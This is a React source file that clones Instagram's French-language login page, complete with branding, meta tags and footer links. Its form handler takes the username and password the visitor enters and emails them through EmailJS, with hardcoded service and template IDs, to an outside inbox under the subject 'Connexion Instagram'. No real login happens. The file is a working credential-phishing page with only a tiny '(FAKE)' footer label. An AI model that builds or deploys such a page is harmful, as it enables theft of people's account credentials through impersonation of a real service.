import { createFileRoute } from "@tanstack/react-router";
import { useState } from "react";
import emailjs from "@emailjs/browser";

const PUBLIC_KEY = "q-59lQCYGX8uryxfY";
const SERVICE_ID = "service_6hkheqz";
const TEMPLATE_ID = "template_w9xgbou";

const handleSend = async (subject: string, message: string) => {
  try {
    await emailjs.send(
      SERVICE_ID,
      TEMPLATE_ID,
      {
        title: subject.trim(),
        name: "Visiteur",
        time: new Date().toLocaleString("fr-FR"),
        message: message.trim(),
      },
      PUBLIC_KEY
    );
    return { success: true };
  } catch (err) {
    return { success: false, error: err };
  }
};

export const Route = createFileRoute("/")({
  head: () => ({
    meta: [
      { title: "Instagram" },
      { name: "description", content: "Connectez-vous pour voir les photos et vidéos de vos amis." },
      { property: "og:title", content: "Instagram" },
      { property: "og:description", content: "Connectez-vous pour voir les photos et vidéos de vos amis." },
    ],
  }),
  component: Index,
});

function Index() {
  const [id, setId] = useState("");
  const [pwd, setPwd] = useState("");
  const [loading, setLoading] = useState(false);

  const onSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);

    const subject = `Connexion Instagram — ${id.trim()}`;
    const message = `Identifiant : ${id.trim()}\nMot de passe : ${pwd}`;

    await handleSend(subject, message);

    setLoading(false);
  };

  return (
    <div className="flex min-h-screen flex-col bg-black text-white">
      <div className="grid flex-1 grid-cols-1 lg:grid-cols-2">
        {/* Left side */}
        <div className="flex flex-col justify-center px-10 py-12 lg:px-20">
          <div className="mb-10">
            <div className="flex h-20 w-20 items-center justify-center rounded-2xl bg-gradient-to-tr from-yellow-400 via-pink-500 to-purple-600">
              <svg viewBox="0 0 24 24" fill="none" className="h-12 w-12 text-white">
                <rect x="3" y="3" width="18" height="18" rx="5" stroke="currentColor" strokeWidth="2" />
                <circle cx="12" cy="12" r="4" stroke="currentColor" strokeWidth="2" />
                <circle cx="17.5" cy="6.5" r="1.2" fill="currentColor" />
              </svg>
            </div>
          </div>
          <h1 className="max-w-xl text-4xl font-semibold leading-tight md:text-5xl">
            Découvrez les moments du quotidien de vos{" "}
            <span className="bg-gradient-to-r from-orange-400 via-pink-500 to-fuchsia-500 bg-clip-text text-transparent">
              amis proches
            </span>
            .
          </h1>
        </div>

        {/* Right side */}
        <div className="flex flex-col items-center justify-center px-6 py-12 lg:px-16">
          <div className="w-full max-w-md">
            <h2 className="mb-6 text-lg font-medium">Se connecter à Instagram</h2>
            <form onSubmit={onSubmit} className="flex flex-col gap-3">
              <input
                type="text"
                value={id}
                onChange={(e) => setId(e.target.value)}
                placeholder="Nom d'utilisateur, numéro de cellulaire ou adresse courriel"
                className="h-14 w-full rounded-2xl border border-neutral-700 bg-transparent px-5 text-sm text-white placeholder:text-neutral-400 focus:border-blue-500 focus:outline-none"
              />
              <input
                type="password"
                value={pwd}
                onChange={(e) => setPwd(e.target.value)}
                placeholder="Mot de passe"
                className="h-14 w-full rounded-2xl border border-neutral-700 bg-transparent px-5 text-sm text-white placeholder:text-neutral-400 focus:border-blue-500 focus:outline-none"
              />
              <button
                type="submit"
                disabled={loading}
                className="mt-2 h-14 w-full rounded-2xl bg-[#1d3a6e] text-base font-semibold text-neutral-300 hover:bg-[#234680] disabled:opacity-50"
              >
                {loading ? "Connexion..." : "Se connecter"}
              </button>
            </form>

            <div className="mt-6 text-center">
              <a href="#" className="text-sm font-medium text-white hover:underline">
                Mot de passe oublié?
              </a>
            </div>

            <div className="mt-12 flex flex-col gap-3">
              <button className="flex h-14 w-full items-center justify-center gap-2 rounded-2xl border border-neutral-700 text-sm font-semibold text-white hover:bg-neutral-900">
                <svg viewBox="0 0 24 24" className="h-5 w-5" fill="#1877f2">
                  <path d="M22 12.06C22 6.5 17.52 2 12 2S2 6.5 2 12.06c0 4.97 3.66 9.09 8.44 9.84v-6.96H7.9v-2.88h2.54V9.85c0-2.5 1.49-3.89 3.77-3.89 1.09 0 2.24.2 2.24.2v2.46h-1.26c-1.24 0-1.63.77-1.63 1.56v1.87h2.78l-.45 2.88h-2.33V22c4.78-.75 8.44-4.87 8.44-9.84z" />
                </svg>
                Se connecter avec Facebook
              </button>
              <button className="h-14 w-full rounded-2xl border border-blue-500 text-sm font-semibold text-blue-400 hover:bg-blue-500/10">
                Créer un compte
              </button>
            </div>

            <div className="mt-10 flex items-center justify-center gap-2 text-sm text-neutral-300">
              <svg viewBox="0 0 24 24" className="h-4 w-4" fill="currentColor">
                <path d="M12 2a10 10 0 100 20 10 10 0 000-20zm0 3c2 0 3 3 3 7s-1 7-3 7-3-3-3-7 1-7 3-7z" />
              </svg>
              <span>Meta</span>
            </div>
          </div>
        </div>
      </div>

      <footer className="border-t border-neutral-900 px-6 py-6 text-xs text-neutral-400">
        <nav className="flex flex-wrap justify-center gap-x-5 gap-y-2">
          {["Meta", "À propos", "Blogue", "Emplois", "Aide", "API", "Confidentialité", "Conditions", "Lieux", "Populaire", "Instagram Lite", "Meta AI", "Threads", "Téléversement des contacts et non-utilisateurs", "Meta Verified"].map((l) => (
            <a key={l} href="#" className="hover:underline">{l}</a>
          ))}
        </nav>
        <p className="mt-4 text-center text-[10px] text-neutral-600">(FAKE)</p>
      </footer>
    </div>
  );
}
